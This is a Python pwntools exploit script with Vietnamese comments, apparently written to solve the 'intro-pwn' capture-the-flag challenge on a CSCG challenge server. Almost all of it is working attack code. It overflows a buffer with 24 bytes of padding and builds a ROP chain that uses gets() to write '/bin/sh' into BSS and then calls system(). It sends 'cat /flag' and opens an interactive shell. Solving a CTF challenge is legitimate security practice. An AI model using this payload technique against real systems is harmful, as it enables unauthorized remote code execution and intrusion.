from pwn import *
import time

# Thiết lập binary
exe = ELF('./intro-pwn')
context.binary = exe

# Kết nối (Sử dụng ssl=True vì bạn đang chạy qua proxy của CSCG)
p = remote('qsrp73r4rk463pfftmdjt4bpwd-1024-intro-pwn-1.challenge.cscg.live', 443, ssl=True)

# Lấy các gadget cần thiết
rop = ROP(exe)
POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
RET = rop.find_gadget(['ret'])[0] # Gadget "thần thánh" để fix alignment
GETS_PLT = exe.plt['gets']       #
SYSTEM_PLT = exe.plt['system']   #

# Chọn vùng BSS an toàn (ngay sau vùng data một chút)
SAFE_BSS = exe.bss() + 0x100 

log.info(f"Pop RDI: {hex(POP_RDI)}")
log.info(f"Target BSS: {hex(SAFE_BSS)}")

# Payload:
# [Padding] + [RET] + [Ghi /bin/sh vào BSS] + [RET] + [Thực thi system]
padding = b'A' * 24

payload = padding
# Bước 1: Fix alignment và gọi gets(SAFE_BSS)
payload += p64(RET) 
payload += p64(POP_RDI) + p64(SAFE_BSS)
payload += p64(GETS_PLT)

# Bước 2: Fix alignment lần nữa và gọi system(SAFE_BSS)
payload += p64(RET)
payload += p64(POP_RDI) + p64(SAFE_BSS)
payload += p64(SYSTEM_PLT)

# Gửi payload chính để chiếm luồng thực thi
p.sendlineafter(b"What is your name?\n", payload)

# Quan trọng: Đợi 1 chút để chương trình thực sự nhảy vào gets() trong ROP
time.sleep(0.5)

# Gửi chuỗi /bin/sh để gets() lưu vào BSS
# gets() sẽ tự thêm null-byte khi nhận được newline (\n)
p.sendline(b"/bin/sh")

log.success("Đã gửi /bin/sh. Đang đợi shell...")

# Gửi lệnh đọc flag ngay lập tức để kiểm tra
p.sendline(b"cat /flag")
p.interactive()